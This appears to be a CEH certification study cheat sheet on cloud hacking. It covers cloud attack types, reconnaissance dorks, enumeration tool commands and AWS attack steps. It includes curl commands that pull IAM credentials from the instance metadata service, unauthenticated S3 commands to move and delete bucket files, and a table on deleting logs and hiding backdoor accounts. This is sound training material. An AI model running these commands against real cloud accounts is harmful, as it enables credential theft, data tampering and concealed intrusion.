# CEH Module 19 — Cloud Computing: Detailed Methodology Cheat Sheet

Source: Module 19_ Cloud Computing.pdf
Module: Cloud Computing (Module 19 of CEH v12/AI-enhanced edition)

---

## PART 1: CLOUD COMPUTING CONCEPTS

### 1. Cloud Deployment Models
- **Public Cloud** — resources owned and operated by a third-party CSP, shared over the Internet
- **Private Cloud** — infrastructure operated solely for one organization; managed internally or by third party
- **Hybrid Cloud** — composition of two or more clouds (private/community/public) bound by standardized/proprietary technology enabling data/application portability
- **Community Cloud** — infrastructure shared by several organizations from a specific community with common concerns (mission, security, policy, compliance)

### 2. Cloud Service Models
| Model | Description | Responsibility Split |
|-------|-------------|----------------------|
| **IaaS** | Provides virtualized computing resources over the Internet (VMs, storage, networks); consumer manages OS, applications, middleware; CSP manages physical hardware, virtualization | Consumer: OS, apps, data; CSP: hardware, hypervisor |
| **PaaS** | Provides platform allowing customers to develop, run, manage applications without infrastructure complexity; consumer manages applications and data; CSP manages runtime, middleware, OS, virtualization, servers, storage, networking | Consumer: apps, data; CSP: platform + infrastructure |
| **SaaS** | Software delivered over the Internet; consumer uses application; CSP manages everything including application and data | Consumer: usage/configuration; CSP: everything |

### 3. Cloud Characteristics
On-demand self-service, broad network access, resource pooling, rapid elasticity, measured service, multi-tenancy.

### 4. Cloud Threat Categories (non-exhaustive)
- Cloud Malware Injection Attack
- Multi-Cloud Attack
- Privilege Escalation via CSR API / Elevation Control
- Metadata Spoofing
- DoS/DDoS
- Cryptojacking
- Cloudborne (firmware backdoor on bare-metal)
- Golden SAML
- Living Off the Cloud (LotC)
- Cloud Snooper
- Cache Poisoned DoS (CPDoS)

---

## PART 2: CLOUD ATTACKS — STEPS, TECHNIQUES, TACTICS

---

### 5. CRYPTOJACKING ATTACK
**Steps:**
1. Attacker compromises a cloud service / injects crypto-mining script into web page
2. When victim connects to the compromised cloud service, the mining script executes automatically
3. Victim naively mines cryptocurrency on behalf of attacker, adding new blocks to blockchain
4. Attacker receives cryptocurrency reward for each new block added

**Tools:** CoinHive miner script, CoinBlocker blacklist/blackholing

---

### 6. CLOUDBORNE ATTACK (Bare-Metal Cloud Firmware Backdoor)
**Concept:** Vulnerability in bare-metal cloud server allowing attacker to implant persistent backdoor in firmware (BMC/IPMI) that survives server reallocation to new clients.

**Attack Steps:**
1. Attacker exploits vulnerability in Supermicro hardware to overwrite firmware in baseboard management controller (BMC) of bare-metal server
2. BMC has remote management power (provisioning, OS reinstallation, troubleshooting via IPMI without physical access)
3. If firmware re-flash (factory default, complete memory erase) is not properly implemented during reclamation, backdoor stays active and travels with server to new customer
4. Malicious backdoor allows attacker direct hardware access, bypassing security mechanisms to:
   - Monitor new customer activities
   - Disable application/server
   - Intercept data
   - Launch ransomware attacks

**Tools:** IPMI, BMC exploitation tools

---

### 7. INSTANCE METADATA SERVICE (IMDS) ATTACK
**Concept:** IMDS provides instance info, network details, software config, and role credentials. Attackers exploit zero-day vulnerability on target app server or leaked info via reverse proxy to access instance metadata and cloud resources.

**How the Attack is Launched:**
1. Attacker exploits zero-day vulnerability or reverse proxy on target application server
2. Attacker compromises the cloud instance and acquires instance metadata
3. Attacker uses obtained credentials to access cloud resources

**IMDS Versions:** IMDSv1 (vulnerable to SSRF), IMDSv2 (session-token based, recommended)

---

### 8. CACHE POISONED DENIAL OF SERVICE (CPDoS) / CDN CACHE POISONING
**Concept:** Attacker creates malformed/oversized HTTP requests to trick origin web server into returning malicious/error content, cached at CDN servers, delivered to legitimate users → DoS.

**Steps for CDN Cache Poisoning DoS:**
1. Attacker requests resource from target web server with malicious HTTP header
2. If intermediary CDN lacks cache, request forwarded to origin web server which returns error (malicious request)
3. Error page cached instead of genuine page at CDN server
4. Users receive cached error page (e.g., "404 Not Found") when accessing resource
5. CDN broadcasts same error page across connected users, making services unreachable

---

### 9. CLOUD SNOOPER ATTACK
**Concept:** Attack targets AWS security groups (SGs) to compromise server and exfiltrate data stealthily. Exploits weak firewall config. SGs intended to allow only traffic to ports 80/443. Attackers install rootkits via traffic filter weaknesses, supply-chain attacks, or SSH brute-force. C2 packets masquerade as legitimate traffic.

**Steps:**
1. Attacker sends specially created C2 packets with normal traffic to target server, destination ports 80 and 443 (fooling perimeter firewall)
2. Firewall allows packets (all contain ports 80/443)
3. Rootkit listener intercepts traffic toward server, recreates packets with source ports 1010, 2020, 6060, 7070, 8080, or 9999, transmits to backdoor Trojan installed by rootkit
4. Backdoor Trojan executes C2 commands, sends data back to rootkit after collecting from target server
5. Rootkit reconstructs packets with source ports 80/443 to bypass firewall and exfiltrate data

---

### 10. GOLDEN SAML ATTACK
**Concept:** Targets identity providers (e.g., ADFS) using SAML protocol for authentication/authorization. Attacker gains admin access to IdP user profile, exploits token signing certificates to forge SAML tokens/responses by manipulating SAML assertions.

**Attack Scenario:**
1. Attacker gains access to ADFS server (identity provider), steals certificate and encryption key that signs assertion
2. User attempts to access service; service provider redirects request to identity provider
3. Attacker intercepts redirect request, sends back SAML response with forged assertion values using stolen keys
4. Service provider allows attacker access to federated services associated with target user account

---

### 11. LIVING OFF THE CLOUD (LOTC) ATTACK
**Concept:** Modern "living off the land" evolution targeting victim's SaaS/IaaS apps for malicious activities (data exfiltration, crypto mining, DDoS). Cloud services can't be blocked by organizations.

**How the Attack Works:**
1. Attacker gains initial access via phishing emails, exploiting vulnerabilities, or stolen credentials
2. Attacker performs lateral movement using legitimate tools in victim system (CMD, PowerShell, Certutil)
3. Attacker delivers malware payloads using cloud storage services (Dropbox, Google Drive)
4. Attacker creates covert channels/C2 using victim's cloud services (Ngrok)
5. Attacker hosts malware on cloud storage, sends phishing links from trusted domains, performs data exfiltration
6. Attacker uses victim's SaaS/IaaS apps to blend with legitimate cloud traffic, maintaining long-term access undetected

---

### 12. SESSION HIJACKING USING XSS
**Concept:** Attackers use XSS to steal cookies used in user authentication. Inject website with malicious code executed by browser; stolen cookies exploited to gain unauthorized access.

**Steps:**
1. Attacker hosts web page with malicious script on cloud server
2. User views attacker's page; HTML with malicious script runs on user's browser
3. Malicious script collects/sends user's cookies and redirects user to attacker's server
4. Attacker uses stolen session cookies to exploit active sessions

**Note:** Attackers can also predict or sniff session IDs.

---

### 13. SESSION HIJACKING USING SESSION RIDING (CSRF)
**Concept:** Attackers exploit websites via cross-site request forgery to transmit unauthorized commands. Attacker "rides" an active session by sending email or tricking user into visiting malicious webpage during login to target site.

**Steps:**
1. User logs into trusted site; server stores session ID in cookie
2. Attacker lures victim to malicious website
3. Attacker sends request to cloud server from user's browser using stolen session cookie
4. Commands: modify/delete user data, perform online transactions, reset passwords

---

### 14. DNS ATTACKS
**Types:**
- **DNS Poisoning:** Divert users to spoofed website by poisoning DNS server or DNS cache
- **Cybersquatting:** Register domain similar to CSP for phishing scams
- **Domain Hijacking:** Steal CSP domain name
- **Domain Snipping:** Register expired domain name

**DNS Cache Poisoning Steps:**
1. User queries internal DNS server for domain info
2. Internal DNS server asks respective cloud server for DNS info
3. Attacker blocks DNS response from cloud server, sends response with IP of fake website
4. Internal DNS cache updates with IPs of counterfeit websites, directs users to fake sites

---

### 15. SQL INJECTION ATTACKS
**Concept:** Attackers target SQL servers running vulnerable DB applications. Insert malicious code into standard SQL to gain unauthorized access to database and confidential info. Perform when applications use input to construct dynamic SQL statements. Can manipulate DB contents, retrieve sensitive data, remotely execute system commands, take control of webserver.

---

### 16. CRYPTANALYSIS ATTACKS
**Concept:** Insecure/obsolete encryption makes cloud services susceptible. Critical flaws in crypto algorithm implementations (weak RNG) turn strong encryption weak/broken. Novel methods break cryptography. Partial info obtained from encrypted data by monitoring clients' query access patterns and analyzing accessed positions.

---

### 17. DOS AND DDOS ATTACKS
**Concept:** DoS on CSP leaves tenants without account access. Multiple tenants share CPU, memory, disk, bandwidth. Attacker gains access, generates false data/resource requests/code running in legitimate users' apps. Server reaches threshold, offloads jobs to other servers; cascades through inline servers; attacker engages whole cloud system by interfering with one server's processing. Legitimate users unable to access services.

**DoS Methods:** Flooding server with requests to consume all resources; passing malicious input crashing app process; entering wrong passwords continuously to lock accounts.

**DDoS:** DoS launched via botnet (network of compromised machines/zombies). Handler infects large number of computers; attacker floods cloud server with multiple requests consuming excess resources.

---

### 18. MAN-IN-THE-BROWSER ATTACK
**Concept:** Targets user's web-browser by injecting sophisticated malware (bots) allowing attackers to monitor info shared between browser and cloud application. Injected code exfiltrates login credentials (username/passwords) to attacker. Attacker validates credentials on cloud server and performs malicious activities on behalf of user without user's awareness.

---

### 19. METADATA SPOOFING ATTACK
**Concept:** Cloud service metadata describes details of services (location of network components, security requirements, data formats). Metadata spoofing changes/modifies service metadata in WSDL file where info about service instances stored. Once manipulated file deployed, cloud users redirected to unknown places (similar to DNS spoofing).

---

### 20. CLOUD MALWARE INJECTION ATTACK
**Concept:** Attackers install malicious service implementations or VMs into cloud services running as SaaS, PaaS, or IaaS. Once cloud abused, cloud user redirected to attacker's website where attacker can eavesdrop on communication, steal/modify data.

---

### 21. MULTI-CLOUD ATTACK
**Concept:** Attackers leverage vulnerabilities across multiple CSPs used by organization. Exploit misconfigurations, weak access controls, compromised credentials to gain unauthorized access to different cloud environments. Move laterally between cloud services via inter-cloud APIs or network bridges. Manipulate resources for data exfiltration, malware deployment, persistent access.

---

### 22. PRIVILEGE ESCALATION WITH CSR API (Kubernetes)
**Concept:** Certificate Signing Requests (CSR) API in Kubernetes manages CSRs requested from CA. Attackers exploit CSR API vulnerabilities to gain unauthorized privileges within K8s cluster.

**Steps:**
1. Attacker creates CSR requesting certificate from service account/user with elevated permissions
2. After CSR created, attacker leverages poorly configured security controls to obtain CSR approval, forcing Kubernetes to issue certificate
3. Attacker uses issued certificate to authenticate an entity with elevated permission granted by approved CSR

---

### 23. PRIVILEGE ESCALATION BY ABUSING ELEVATION CONTROL MECHANISM (JIT ACCESS)
**Concept:** Just-In-Time (JIT) access is security model allowing temporary permission for specific tasks within timeframe. Attackers abuse permission configurations to gain unauthorized/temporarily elevated access to cloud resources.

**Examples:**
- **AWS:** Attackers with PassRole permission can enable service they create to assume a role, granting elevated privileges beyond original scope
- **GCP:** Users with iam.serviceAccountUser role can attach service account to resource, accessing privileged accounts

---

### 24. CLOUD MALWARE

| Malware | Description |
|---------|-------------|
| **Cuttlefish Zero-Click Malware** | Packet-sniffing malware masquerading as legitimate software; infiltrates SOHO/enterprise routers by exploiting vulnerabilities; covertly steals cloud authentication data. Deploys bash script to collect host-based data sent to C2 server in cloud. Downloads/executes malicious binary for customized SOHO OS architectures. Installs packet filter to inspect outbound connections, monitor cloud traffic, engages based on criteria. Monitors all traffic, activates on specific activities. C2 sends updated rules via config file in cloud. Hijacks DNS and HTTP traffic to private IPs; activates cloud sniffer to steal credentials for public IP traffic. |
| **Denonia** | Cloud malware |
| **LemonDuck** | Cloud malware |
| **RansomCloud** | Cloud malware |
| **DBatLoader / ModiLoader** | Cloud malware |
| **Goldbackdoor** | Cloud malware |

---

## PART 3: CLOUD HACKING METHODOLOGY

### 25. Four-Phase Cloud Hacking Methodology

| Phase | Description | Tools |
|-------|-------------|-------|
| **1. Information Gathering** | Collect data on target cloud infrastructure: network topology, IP addresses, domain names, subdomains, user accounts, publicly available info. Techniques: network scanning, social engineering, DNS interrogation, web scraping. | Nmap, Shodan, Recon-ng |
| **2. Vulnerability Assessment** | Identify/evaluate security weaknesses: misconfigurations, unpatched software, flaws in cloud networks/apps/services. Automated and manual techniques. | Tenable Nessus, OpenVAS, Qualys |
| **3. Exploitation** | Actively exploit identified vulnerabilities to gain unauthorized access/control. Custom scripts, exploit frameworks, tools. Metasploit, sqlmap, thc-hydra. Techniques: injecting malicious code, bypassing authentication, exploiting application flaws. | Metasploit, sqlmap, thc-hydra |
| **4. Post-Exploitation** | Maintain access, cover tracks, delve deeper. Establish persistence (backdoors, privilege escalation, C2 channels). Cobalt Strike, Metasploit. Goals: long-term access, data exfiltration, prepare further attacks, conceal activities. | Cobalt Strike, Metasploit |

---

## PART 4: CLOUD RECONNAISSANCE

### 26. IDENTIFYING TARGET CLOUD ENVIRONMENT
Recognize/profiling cloud infrastructure (AWS, Azure, GCP). Understand technologies, services, configurations. Tailor methods to exploit cloud-specific vulnerabilities/misconfigurations.

**Tools:** Shodan, Censys

### 27. SHODAN SEARCH FILTERS FOR CLOUD RECON

| Filter | Purpose |
|--------|---------|
| `port:443` | Search for HTTPS services (commonly used for web services in cloud) |
| `ssl.cert.issuer.cn:Amazon` | SSL certificates issued by Amazon → AWS-hosted services |
| `cloud.region:[Region_code]` | Narrow to specific geographic region within cloud provider infrastructure |
| `org:Microsoft` | Devices/services belonging to Microsoft → Azure-hosted infrastructure |
| `product:Kubernetes` | Instances of Kubernetes |
| `org:Amazon` | Services hosted on Amazon's infrastructure → AWS-hosted services |
| `ssl.cert.subject.cn:azure` | SSL certificates mentioning Azure in subject CN → Azure-hosted services |
| `tag:cloud` | Assets tagged as cloud infrastructure (enterprise users only) |
| `net:52.0.0.0/8` | Search within IP range (e.g., AWS 52.0.0.0/8) |
| `http.html:"s3.amazonaws.com"` | Instances where HTML mentions s3.amazonaws.com → AWS S3 buckets |
| `Amazon web services Facebook` | AWS-hosted services/infrastructure used by Facebook (IPs, open ports, banners, S3 buckets, EC2 instances) |

---

### 28. MASSCAN — DISCOVERING OPEN PORTS AND SERVICES
Masscan scans large networks/entire Internet within minutes. Identifies open ports/services on cloud infrastructure (AWS, Azure, GCP).

**Commands:**
```
sudo masscan -p0-65535 [target_IP_address] --rate=[rate]
    -p0-65535: Scans all ports from 0 to 65535
    [target_IP_address]: Target IP address
    --rate=[rate]: Packets per second

sudo masscan -p0-65535 [target_IP_address] --rate=[rate] -oX [scan_results].xml
    -oX: Save results in XML format

sudo masscan -p0-65535 [target_IP_address] --rate=[rate] -oJ scan_results.json
    -oJ: Save results in JSON format
```

---

## PART 5: VULNERABILITY SCANNING

### 29. PROWLER — VULNERABILITY SCANNING
Source: https://github.com
240+ controls covering CIS, NIST 800, NIST CSF, CISA, RBI, FedRAMP, PCI-DSS, GDPR, HIPAA, FFIEC, SOC2, GXP, AWS Well-Architected Framework Security Pillar, AWS FTR, ENS.

**Commands:**
```
prowler [provider]                                          # Start scanning (provider: aws/azure/gcp/kubernetes)
prowler [provider] -M csv json-asff json-ocsf html          # Generate reports (CSV, JSON-OCSF, JSON-ASFF, HTML)
prowler azure --checks storage_blob_public_access_level_is_disabled   # Specific check
prowler aws --services s3 ec2                               # Specific services
prowler gcp --services iam compute                          # GCP specific services
prowler kubernetes --services etcd apiserver                # Kubernetes services
prowler aws --profile custom-profile --filter-region [region_1] [region_2]   # AWS profile + region filter
prowler azure --az-cli-auth --subscription-ids [sub1] [sub2] ... [subN]      # Specific Azure subscription
prowler gcp --project-ids [Project_ID_1] [Project_ID_2] ... [Project_ID_N]   # Specific GCP projects
```

---

### 30. CLOUDSPOILT — IDENTIFYING MISCONFIGURATIONS IN CLOUD RESOURCES
Source: https://github.com
Identifies misconfigurations/security risks across cloud resources. Supports mapping plugins to compliance policies (HIPAA, CIS Benchmarks). Generates detailed reports.

**Configuration Files:**
```json
// AWS
{ "accessKeyId": "YOURACCESSKEY", "secretAccessKey": "YOURSECRETKEY" }

// Azure
{ "ApplicationID": "YOURAZUREAPPLICATIONID", "KeyValue": "YOURAZUREKEYVALUE", "DirectoryID": "YOURAZUREDIRECTORYID", "SubscriptionID": "YOURAZURESUBSCRIPTIONID" }

// GCP
{ "type": "service_account", "project": "GCPPROJECTNAME", "client_email": "GCPCLIENTEMAIL", "private_key": "GCPPRIVATEKEY" }
```

**Commands:**
```
./index.js                                                  # Standard scan
./index.js --compliance=hipaa                               # HIPAA scan mapping
./index.js --compliance=pci                                 # PCI scan mapping
./index.js --compliance=cis                                 # CIS Benchmarks scan mapping
./index.js --console=text                                   # Plain text output instead of tabular
./index.js --csv=file.csv --console=table                   # Table output + save CSV
```

---

## PART 6: CLEANUP AND MAINTAINING STEALTH

After compromising cloud environment, clean traces and maintain stealth:

| Technique | Description |
|-----------|-------------|
| **Log Manipulation** | Delete or modify logs to remove/hide entries recording malicious actions |
| **Removing Credentials and Access Management** | Remove temporary credentials/tokens/keys; create hidden backdoors via hidden accounts/access methods blending into legitimate activities |
| **Manipulating System and Service Configurations** | Eliminate visible changes during attack; disable/modify alerts revealing presence |
| **Implementing Persistence Mechanisms** | Hide malicious code through legitimate processes/services; use legitimate built-in cloud tools/scripts to avoid suspicion |

---

## PART 7: AWS HACKING

### 31. ENUMERATING S3 BUCKETS

**Techniques:**
- **Inspecting HTML:** Analyze HTML source code to find URLs in target S3 buckets
- **Brute-forcing URL:** Brute-force bucket name in `http://s3.amazonaws.com/[bucket_name]`; use Burp Suite (Burp Intruder)
- **Advanced Google Hacking / Google Dorks:**
  - `inurl: s3.amazonaws.com`
  - `inurl: s3.amazonaws.com/audio/`
  - `inurl: s3.amazonaws.com/video/`
  - `inurl: s3.amazonaws.com/backup/`
  - `inurl: s3.amazonaws.com/movie/`
  - `inurl: s3.amazonaws.com/image/`
  - `site:s3.amazonaws.com inurl:facebook`
  - `site:s3.amazonaws.com intitle:facebook`
  - `inurl:"s3.amazonaws.com" intext:"facebook"`
  - `inurl:"s3.amazonaws.com" "facebook"`
  - `site:s3.amazonaws.com "facebook"`

### 32. S3SCANNER — ENUMERATING S3 BUCKETS
Source: https://github.com
Identifies open S3 buckets; retrieves content and ACL info (read/write permissions).

**Commands:**
```
s3scanner -bucket [filename]                                    # Scan single bucket
s3scanner -bucket-file [filename].txt -enumerate                # Scan all bucket names in file
s3scanner -bucket-file names.txt                                # Scan each bucket name in file
s3scanner -bucket [filename] -threads 8                         # Scan with 8 threads
```

### 33. BUCKETLOOT — ENUMERATING S3 BUCKET PERMISSIONS
Source: https://github.com
Automated S3-compatible bucket inspector; enumerates/checks permissions; extracts URLs/subdomains/domains from exposed buckets.

**Commands:**
```
python bucketloot.py -l [file_with_bucket_names]    # List potentially publicly accessible buckets
python bucketloot.py -c [file_with_bucket_names]    # Check permissions of listed buckets
python bucketloot.py -d [file_with_bucket_names]    # Download data from publicly accessible buckets
```

### 34. CLOUDBRUTE — ENUMERATING S3 BUCKETS
Source: https://github.com
Finds target company's infrastructure, files, apps on cloud providers (Amazon, Google, Microsoft, DigitalOcean, Alibaba, Vultr, Linode). Cloud detection via IPINFO API and source code. Dictionary/brute-force attacks to discover cloud resources.

**Steps:**
```
cd Cloudbrute
./cloudbrute -d [target.com] -k [keyword] -t 80 -T 10 -w /[path_to_wordlist].txt
    -d: Target bucket hosting domain (e.g., amazon.com)
    -k: Keyword/pattern to search within target domain (e.g., facebook)
    -t: Threads (e.g., 80)
    -T: Timeout option (e.g., 10)
    -w: Wordlist file (e.g., bucket_list.txt)
```
Alternatively: Azure buckets → change `-d` to `microsoft.com`; GCP buckets → change `-d` to `google.com`.

### 35. ENUMERATING EC2 INSTANCES
**AWS CLI Commands:**
```
aws ec2 describe-instances                                      # List EC2 instances
aws ec2 describe-instances --filters Name=metadata-options.http-tokens,Values=optional   # Check Metadata API v1 (easier to exfiltrate access keys)
aws ec2 describe-instance-attribute --instance-id [id] --attribute userData --output text --query "UserData.Value" \| base64 --decode   # Get user data, search for secrets
aws ec2 describe-volumes                                        # List volumes
aws ec2 describe-snapshots                                      # List snapshots, check public volumes
aws ec2 describe-security-groups                                # List security groups
aws ec2 describe-security-groups --filters Name=ip-permission.from-port,Values=22 Name=ip-permission.to-port,Values=22 Name=ip-permission.cidr,Values='0.0.0.0/0'   # Security groups allowing SSH from Internet
aws ec2 describe-fleet-instances                                # EC2 instances in fleet
aws ec2 describe-fleets                                         # Fleet details
aws ec2 describe-hosts                                          # Dedicated hosts
aws ec2 describe-iam-instance-profile-associations              # IAM profile associations
aws iam get-instance-profile --instance-profile-name [profile name]   # Role allocated to instance profile
aws ec2 describe-key-pairs                                      # SSH key names
aws ec2 describe-internet-gateways                              # Internet gateways
aws ec2 describe-local-gateways                                 # Local gateways
aws ec2 describe-nat-gateways                                   # NAT gateways
aws ec2 describe-transit-gateways                               # Transit gateways
aws ec2 describe-vpn-gateways                                   # VPN gateways
aws ec2 describe-vpcs                                           # VPC details
aws ec2 describe-subnets                                        # Subnets
aws ec2 describe-vpc-endpoints                                  # VPC endpoints
aws ec2 describe-vpc-peering-connections                        # Allowed connections between VPC pairs
```

### 36. ENUMERATING AWS RDS INSTANCES
**AWS CLI Commands:**
```
aws rds describe-db-instances                                       # View all provisioned RDS instances
aws rds describe-db-instances --db-instance-identifier mydbinstancecf   # List specific RDS instance
aws rds describe-db-security-groups                                 # DB security groups
aws rds describe-db-instance-automated-backups                      # Automated backups
aws rds describe-db-snapshots                                       # DB snapshots (manual + automated)
aws rds describe-db-snapshots --include-public --snapshot-type public   # Public DB snapshots shareable across accounts
aws rds describe-db-snapshots --snapshot-type public                # Existing public snapshots in account
```
Note: Requires IAM permission `rds:DescribeDBInstances`.

### 37. ENUMERATING AWS ACCOUNT IDs
**Sources:**
- Publicly Shared Resources: Publicly shared AWS resources (e.g., S3 bucket) may contain account ID references
- ARNs: ARNs include AWS account ID; exposed in documentation, error messages, logs
- IAM Policies and Roles: Shared IAM policies/roles may expose account ID

**Activities after obtaining account IDs:** Resource enumeration (discovering users, roles), IAM role assumption, Lambda function invocation.

### 38. ENUMERATING IAM ROLES
**Concept:** Analyze AWS error messages revealing role existence. AWS responses reveal info about role existence on failed assume-role attempts. Fragmented accounts/nodes evade IP/account filtering.

**Information gathered:** Internal software/stacks, IAM usernames (social engineering), AWS services in use, 3rd-party software (CloudSploit, Datadog, Okta).

**Steps:** Enumerate roles → try to assume open role → steal credentials. Error messages confirm role existence but not assumability.

**Tool: Principal Mapper (PMapper)**
Source: https://github.com
Identifies IAM configuration vulnerabilities; visualizes IAM users and roles through directional graph showing privilege escalation opportunities and attack paths.

### 39. ENUMERATING WEAK IAM POLICIES USING CLOUDSPLAINING
Source: https://github.com
Analyzes AWS IAM policies to identify security risks/vulnerabilities. Weak policies → privilege escalation, resource modification, data exfiltration. Generates HTML reports highlighting excessive permissions. Requires read-only access to IAM policies.

**Steps:**
```
Step 1: aws iam get-account-authorization-details --output json > account-auth-details.json
Step 2: cloudsplaining scan --input-file account-auth-details.json --output ./cloudsplaining-report
Step 3: Open generated report in web browser to view weak IAM policies
```

### 40. ENUMERATING AWS COGNITO

**User Pools:**
```
aws cognito-idp list-user-pools                                         # List all user pools
aws cognito-idp describe-user-pool --user-pool-id [UserPoolId]         # Detailed info about specific user pool
```

**Identity Pools:**
```
aws cognito-identity list-identity-pools                                # List all identity pools
aws cognito-identity describe-identity-pool --identity-pool-id [IdentityPoolId]   # Detailed info about specific identity pool
```

**Checking for Existing Users:**
```
aws cognito-idp sign-up --client-id [ClientId] --username [username] --password [password] --user-attributes Name=email,Value=[email]
```

**Required Permissions:**
- User Pools: cognito-idp:ListUserPools, cognito-idp:DescribeUserPool
- Identity Pools: cognito-identity:ListIdentityPools, cognito-identity:DescribeIdentityPool

### 41. ENUMERATING DNS RECORDS OF AWS ACCOUNTS USING GHOSTBUSTER
Source: https://github.com
Gathers DNS records from targeted AWS accounts managed through Amazon Route 53. Imports DNS records from CSV or Cloudflare. Iterates through AWS profiles in .aws/config or .aws/credentials for all regions, pulls subdomain records from Route 53 and Cloudflare, cross-checks with organization-owned IPs to detect takeovers.

**Command:**
```
ghostbuster scan aws --profile [AWS CLI profile name]
```

### 42. ENUMERATING SERVERLESS RESOURCES IN AWS (LAMBDA AND DYNAMODB)
**AWS CLI Commands:**
```
aws lambda list-functions                                               # List all Lambda functions
aws lambda get-function --function-name [function_name]                 # Lambda function info + version
aws lambda get-function-configuration --function-name [function_name]   # Config details including environment variables
aws lambda list-function-url-configs --function-name [function_name]    # Exposed URLs for direct HTTP interaction
aws lambda get-function-url-config --function-name [function_name]      # Config specific to Lambda function URL
aws lambda list-event-source-mappings --function-name [function_name]   # Event sources triggering Lambda function
aws iam list-attached-role-policies --role-name [role_name]             # Managed policies attached to IAM role
aws dynamodb list-tables                                                # DynamoDB table names
aws dynamodb describe-table --table-name [table_name]                   # DynamoDB table details (status, metadata)
aws dynamodb list-global-tables                                         # All DynamoDB global tables
aws apigateway get-rest-apis                                            # API Gateway REST APIs
aws apigateway get-rest-api --rest-api-id [api_id]                      # Specific REST API Gateway info
```

### 43. DISCOVERING ATTACK PATHS USING CARTOGRAPHY
Source: https://github.com
Python-based tool mapping security posture of AWS, GCP, Oracle Cloud, Azure, Okta. Ingests cloud infrastructure, IAM policies, network configs to build graph view. Identifies relationships/dependencies, misconfigurations, vulnerabilities. Visualizes attack paths and privilege escalation.

**Neo4j Queries:**
```
MATCH (aws:AWSAccount)-[r:RESOURCE]->(rds:RDSInstance) return *
    # Identify RDS instances in current AWS account

MATCH (a:AWSAccount)-[:RESOURCE]->(rds:RDSInstance{storage_encrypted:false}) RETURN a.name, rds.id
    # RDS instances with encryption turned off

MATCH (instance:EC2Instance{exposed_internet: true}) RETURN instance.instanceid, instance.publicdnsname
    # EC2 instances directly exposed to Internet
```

**Additional AWS Security Inventory Tools:**
- Starbase, Cloudlist, AWS Recon, aws-inventory, CloudMapper

### 44. DISCOVERING ATTACK PATHS USING CLOUDFOX
Source: https://github.com
CLI tool identifying exploitable attack paths in AWS, Azure, GCP. Scans secrets in EC2 user data, service env vars, workloads with admin permissions, role trusts, hostnames, IPs, filesystems. Detects overpermissive policies, exposed endpoints, privilege escalation.

**Commands:**
```
cloudfox aws --profile [profile-name] all-checks                          # Automated enumeration, all checks
cloudfox aws --profile [profile-name] -v2 access-keys                     # Enumerate active access keys for all users
cloudfox aws --profile [profile-name] -v2 buckets                         # Display buckets + inspection commands
cloudfox aws -p [profile-name] ecs-tasks -v2                              # ECS tasks + cluster, task definition, container instance, launch type, IAM principal
cloudfox aws -p [profile-name] eni -v2                                    # Elastic network interfaces (eni ID, type, external IP, private IP, VPCID, attached instance, description)
cloudfox aws --profile [profile-name] -v2 endpoints                       # Enumerate vulnerable endpoints
cloudfox aws --profile [profile-name] permissions -v2                     # List IAM permissions available to principal (except resource-based)
cloudfox aws --profile [profile-name] -v2 secrets                         # Display secrets from SecretsManager and SSM
cloudfox aws --profile [profile-name] workloads                           # Identify workloads with admin permissions or path to admin
```

### 45. IDENTIFYING SECURITY GROUPS EXPOSED TO THE INTERNET
**AWS Management Console:**
1. Navigate to EC2 Dashboard
2. Select "Security Groups" from sidebar
3. Review inbound/outbound rules for any group allowing access from 0.0.0.0/0

**AWS CLI:**
```
aws ec2 describe-security-groups --filter Name=ip-permission.cidr,Values=0.0.0.0/0,::/0 [--filter Name=ip-permission.from-port,Values=[port numbers]]
    # Identify security groups with vulnerable open ports exposed to Internet
    # --filter Name=ip-permission.cidr,Values=0.0.0.0/0,::/0: filters rules allowing traffic from any IPv4/IPv6
    # --filter Name=ip-permission.from-port,Values=[port numbers]: filters groups allowing traffic on specific ports

aws ec2 authorize-security-group-ingress --group-id [security group ID] --protocol [protocol] --port [port number] --cidr 0.0.0.0/0
    # Define unrestricted network access at a specific port
```
Required permission: `ec2:DescribeSecurityGroups` (AmazonEC2ReadOnlyAccess or higher).

### 46. AWS THREAT EMULATION USING STRATUS RED TEAM
Source: https://github.com
"Atomic Red Team" for the cloud; emulates offensive attack techniques granularly. Supports AWS, GCP, Azure, Kubernetes. Maps techniques to MITRE ATT&CK.

**Commands:**
```
export AWS_PROFILE=my-profile
aws-vault exec sandbox-account                                          # Authenticate to AWS
stratus list --platform AWS --mitre-attack-tactic persistence           # List attack techniques for MITRE ATT&CK 'persistence' tactic against AWS
stratus show [Attack technique]                                         # View details of specific technique
stratus warmup [Attack technique]                                       # Warm up attack technique (spin up prerequisites without detonating)
stratus detonate [Attack technique]                                     # Detonate attack technique
stratus status                                                          # Display current state of attack techniques
stratus cleanup [Attack technique] or stratus cleanup --all             # Clean up leftover infrastructure
```

### 47. GATHERING CLOUD KEYS THROUGH IMDS ATTACK (AWS)
**IMDSv1:**
```
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/     # Identify various associated roles
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/[IAM-Role-Name]   # Obtain cloud keys (role name as suffix)
```
Note: IPv6 address fd00:ec2::254 for Nitro EC2 instances.

**IMDSv2:**
```
TOKEN=`curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"`
curl -H "X-aws-ec2-metadata-token: $TOKEN" -v http://169.254.169.254/latest/meta-data/
```

### 48. EXPLOITING MISCONFIGURED AWS S3 BUCKETS — 6 STEPS
1. **Identify S3 buckets:** Use S3Scanner, lazys3, Bucket Finder, s3-buckets-bruteforcer to find target AWS S3 buckets; gather URLs (http://[bucket_name].s3.amazonaws.com/)
2. **Setup AWS CLI:** Install aws-cli, check version, create account
3. **Extract access keys:** Sign in to https://console.aws.amazon.com/iam/ → Users → Add User → fill details → Create User → download CSV, extract access keys
4. **Configure aws-cli:** `aws configure`
5. **Identify vulnerable S3 buckets:**
   ```
   aws s3 ls s3://[bucket_name]
   aws s3 ls s3://[bucket_name] --no-sign-request
   ```
6. **Exploit S3 buckets:**
   ```
   Reading Files:   aws s3 ls s3://[bucket_name] --no-sign-request
   Moving Files:    aws s3 mv FileName s3://[bucket_name]/test-file.txt --no-sign-request
   Copying Files:   aws s3 cp FileName s3://[bucket_name]/test-file.svg --no-sign-request
   Deleting Files:  aws s3 rm s3://[bucket_name]/test-file.svg --no-sign-request
   ```

### 49. COMPROMISING AWS IAM CREDENTIALS
**Vulnerabilities exploited:**
- **Repository Misconfigurations:** AWS keys hosted in shared storage (Git repo); disgruntled insiders or developers unknowingly share personal AWS keys in public repositories
- **Social Engineering:** Fake emails/calls/SMS trick users into revealing AWS IAM credentials; phishing to steal API keys
